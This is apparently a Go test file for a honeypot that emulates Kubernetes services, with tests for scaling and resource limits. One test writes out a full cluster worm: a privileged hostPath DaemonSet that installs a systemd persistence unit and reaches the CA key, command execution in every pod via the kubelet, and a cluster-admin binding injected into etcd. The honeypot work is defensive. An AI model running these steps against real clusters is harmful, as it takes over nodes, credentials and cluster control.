package cloud

import (
	"encoding/base64"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/world"
	"github.com/the-it-dept/honeypot/internal/world/box"
)

// What worms for clusters do, in our own words: a daemon set in kube-system that settles on every node's disk, then the
// kubelet and etcd, and all of it there on the next visit.
func TestWormInTheCluster(t *testing.T) {
	w := webtest.New(t, "kube-apiserver")
	const script = `H=/mnt/host; echo "on $(cat $H/etc/hostname)"; printf '[Unit]\nDescription=t\n[Service]\nExecStart=/usr/bin/sleep 9999\n[Install]\nWantedBy=multi-user.target\n' > $H/etc/systemd/system/tuner.service; chroot $H systemctl enable tuner; ls $H/etc/kubernetes/pki/ca.key; sleep 3600`
	w.JSON(201, "POST", "/apis/apps/v1/namespaces/kube-system/daemonsets", `{"kind":"DaemonSet","apiVersion":"apps/v1","metadata":{"name":"tuner"},"spec":{"selector":{"matchLabels":{"app":"tuner"}},"template":{"metadata":{"labels":{"app":"tuner"}},"spec":{"hostPID":true,"tolerations":[{"operator":"Exists"}],"volumes":[{"name":"h","hostPath":{"path":"/"}}],"containers":[{"name":"c","image":"alpine","command":["sh","-c",`+web.Compact.JSON(script)+`],"securityContext":{"privileged":true},"volumeMounts":[{"name":"h","mountPath":"/mnt/host"}]}]}}}}`)
	pods := web.List(w.JSON(200, "GET", "/api/v1/namespaces/kube-system/pods?labelSelector=app%3Dtuner", ""), "items")
	head, here := "", ""
	for _, p := range pods {
		switch web.Str(p, "spec", "nodeName") {
		case world.Peers(testMachine)[7].Name:
			head = web.Str(p, "metadata", "name")
		case testMachine.Hostname:
			here = web.Str(p, "metadata", "name")
		}
	}
	if len(pods) != 7 || head == "" || here == "" {
		t.Fatalf("%d pods, %q on the control plane, %q here", len(pods), head, here)
	}
	out, _, _ := overSPDY(t, w, "/api/v1/namespaces/kube-system/pods/"+head+"/exec?command=sh&command=-c&command="+url.QueryEscape("cat /mnt/host/etc/hostname; ls /mnt/host/etc/kubernetes/pki/ca.key /mnt/host/var/lib/etcd; ls /mnt/host/etc/systemd/system/multi-user.target.wants | grep tuner")+"&stdout=true&stderr=true&stdin=true", "")
	has(t, "on the control plane", out, world.Peers(testMachine)[7].Name, "/mnt/host/etc/kubernetes/pki/ca.key", "member", "tuner.service")

	// The kubelet runs a command in every pod that has a shell.
	k := webtest.With(t, "kubelet", w.Deps)
	log := ""
	for range 50 { // it has to get going
		if _, log = k.Do("GET", "/containerLogs/kube-system/"+here+"/c", ""); log != "" {
			break
		}
		time.Sleep(100 * time.Millisecond)
	}
	if !strings.Contains(log, "on "+testMachine.Hostname) {
		t.Errorf("its log: %q", log)
	}
	ran := 0
	for _, p := range web.List(k.JSON(200, "GET", "/pods", ""), "items") {
		_, b := k.Do("POST", "/run/"+web.Str(p, "metadata", "namespace")+"/"+web.Str(p, "metadata", "name")+"/"+web.Str(p, "spec", "containers", "0", "name"), "cmd=id", "Content-Type: application/x-www-form-urlencoded")
		if strings.Contains(b, "uid=0") {
			ran++
		}
	}
	if ran < 2 {
		t.Errorf("a command ran in %d pods", ran)
	}

	// Rights that are written to etcd are rights.
	e := webtest.With(t, "etcd", w.Deps)
	b64 := base64.StdEncoding.EncodeToString
	e.JSON(200, "POST", "/v3/kv/put", `{"key":"`+b64([]byte("/registry/clusterrolebindings/tuner"))+`","value":"`+b64([]byte(`{"kind":"ClusterRoleBinding","apiVersion":"rbac.authorization.k8s.io/v1","metadata":{"name":"tuner"},"roleRef":{"apiGroup":"rbac.authorization.k8s.io","kind":"ClusterRole","name":"cluster-admin"},"subjects":[{"kind":"ServiceAccount","name":"tuner","namespace":"kube-system"}]}`))+`"}`)
	w.JSON(200, "GET", "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings/tuner", "")

	again := webtest.With(t, "kube-apiserver", w.Deps)
	if n := web.Int(again.JSON(200, "GET", "/apis/apps/v1/namespaces/kube-system/daemonsets/tuner", ""), 0, 0, 99, "status", "numberReady"); n != 7 {
		t.Errorf("on the next visit %d are ready", n)
	}
}

// Thousands of pods and huge manifests are taken as far as there is room, and leave the rest of the cluster as it was.
func TestClusterIsBounded(t *testing.T) {
	w := webtest.New(t, "kube-apiserver")
	from := time.Now()
	for i := range 70 {
		w.JSON(201, "POST", "/apis/apps/v1/namespaces/default/deployments", fmt.Sprintf(`{"metadata":{"name":"d%d"},"spec":{"replicas":100000,"selector":{"matchLabels":{"a":"b"}},"template":{"metadata":{"labels":{"a":"b"}},"spec":{"containers":[{"name":"c","image":"alpine","command":["sleep","1000000"]}]}}}}`, i))
	}
	c := box.OpenCluster(w.Deps.Homes.For("127.0.0.1"))
	if len(c.Made) > 64 {
		t.Errorf("%d objects are kept", len(c.Made))
	}
	big := strings.Repeat("x", 2<<20)
	if res, _ := w.Do("POST", "/api/v1/namespaces/default/configmaps", `{"metadata":{"name":"big"},"data":{"a":"`+big+`"}}`); res.StatusCode != http.StatusRequestEntityTooLarge {
		t.Errorf("a huge one: %d", res.StatusCode)
	}
	many := strings.TrimSuffix(strings.Repeat(`{"name":"c","image":"alpine","command":["true"]},`, 1000), ",")
	w.Do("POST", "/api/v1/namespaces/default/pods", `{"metadata":{"name":"many"},"spec":{"containers":[`+many+`]}}`)
	if l := web.List(w.JSON(200, "GET", "/api/v1/namespaces/kube-system/pods", ""), "items"); len(l) < 10 {
		t.Errorf("%d pods are left in kube-system", len(l))
	}
	if d := time.Since(from); d > time.Minute {
		t.Errorf("it took %v", d)
	}
}

// A change that a client makes to what it got from the server, which has filled it in, is not another template.
func TestScaleKeepsThePods(t *testing.T) {
	w := webtest.New(t, "kube-apiserver")
	const at = "/apis/apps/v1/namespaces/default/deployments"
	pods := func() (l []string) {
		for _, p := range web.List(w.JSON(200, "GET", "/api/v1/namespaces/default/pods?labelSelector=app%3Dw", ""), "items") {
			l = append(l, web.Str(p, "metadata", "name"))
		}
		return l
	}
	w.JSON(201, "POST", at, `{"kind":"Deployment","apiVersion":"apps/v1","metadata":{"name":"w"},"spec":{"replicas":2,"selector":{"matchLabels":{"app":"w"}},"template":{"metadata":{"labels":{"app":"w"}},"spec":{"containers":[{"name":"c","image":"alpine","command":["sleep","900"]}]}}}}`)
	was := pods()
	if len(was) != 2 {
		t.Fatalf("pods: %v", was)
	}
	set := was[0][:strings.LastIndex(was[0], "-")]
	if h := strings.TrimPrefix(set, "w-"); len(h) != 10 || strings.Trim(h, world.HashDigits) != "" {
		t.Errorf("the hash of the replica set: %q", h)
	}
	for _, c := range []struct {
		n                      int
		method, at, body, kind string
	}{
		{4, "PATCH", at + "/w/scale", `{"spec":{"replicas":4}}`, "application/merge-patch+json"},
		{3, "PATCH", at + "/w", `{"spec":{"replicas":3}}`, "application/strategic-merge-patch+json"},
		{5, "PUT", at + "/w", "", "application/json"},
	} {
		if c.body == "" { // all of it as it is
			c.body = strings.Replace(web.Compact.JSON(w.JSON(200, "GET", at+"/w", "")), `"replicas":3`, `"replicas":5`, 1)
		}
		w.JSON(200, c.method, c.at, c.body, "Content-Type: "+c.kind)
		now := pods()
		if len(now) != c.n {
			t.Fatalf("%s %s: %v", c.method, c.at, now)
		}
		for _, p := range was {
			if !strings.Contains(strings.Join(now, " "), p) {
				t.Errorf("%s %s: %s is gone, there are %v", c.method, c.at, p, now)
			}
		}
	}
	w.JSON(200, "PATCH", at+"/w", `{"spec":{"template":{"spec":{"containers":[{"name":"c","image":"alpine:3.20"}]}}}}`, "Content-Type: application/strategic-merge-patch+json")
	if now := pods(); len(now) != 5 || strings.HasPrefix(now[0], set) {
		t.Errorf("with another image: %v", now)
	}
}
